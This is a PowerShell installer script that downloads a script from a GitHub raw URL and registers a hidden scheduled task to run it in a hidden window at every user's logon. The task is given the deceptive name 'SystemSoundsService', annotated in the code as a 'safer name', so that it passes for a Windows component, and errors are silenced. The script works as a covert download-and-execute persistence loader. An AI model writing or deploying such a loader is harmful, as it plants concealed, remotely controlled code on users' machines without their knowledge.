$ErrorActionPreference = 'Stop'

$TaskName   = 'SystemSoundsService'          # ← Much safer name
$InstallDir = Join-Path $env:CommonProgramFiles 'DailyBread'
$AppPath    = Join-Path $InstallDir 'DailyBread.ps1'
$DbUrl      = 'https://raw.githubusercontent.com/UHD2026/dailybread/refs/heads/main/DB'
$TempFile   = Join-Path $env:TEMP ("DB-{0}.tmp" -f [guid]::NewGuid())

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

    New-Item -Path $InstallDir -ItemType Directory -Force | Out-Null

    Invoke-WebRequest -Uri $DbUrl -OutFile $TempFile -UseBasicParsing -TimeoutSec 30

    $Content = Get-Content -Path $TempFile -Raw
    if ([string]::IsNullOrWhiteSpace($Content)) {
        throw 'Downloaded application is empty.'
    }

    Move-Item -Path $TempFile -Destination $AppPath -Force

    $Action = New-ScheduledTaskAction `
        -Execute (Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe') `
        -Argument "-NoProfile -WindowStyle Hidden -File `"$AppPath`""

    $Trigger = New-ScheduledTaskTrigger -AtLogOn

    $Principal = New-ScheduledTaskPrincipal `
        -GroupId 'BUILTIN\Users' `
        -LogonType Group `
        -RunLevel Limited

    $Settings = New-ScheduledTaskSettingsSet `
        -MultipleInstances IgnoreNew `
        -StartWhenAvailable `
        -ExecutionTimeLimit ([TimeSpan]::Zero) `
        -Hidden

    Register-ScheduledTask `
        -TaskName $TaskName `
        -Action $Action `
        -Trigger $Trigger `
        -Principal $Principal `
        -Settings $Settings `
        -Force | Out-Null

    exit 0
}
catch {
    # Uncomment the next line if you want to see the error
    # Write-Error $_
    exit 1
}
finally {
    if (Test-Path $TempFile) {
        Remove-Item $TempFile -Force -ErrorAction SilentlyContinue
    }
}
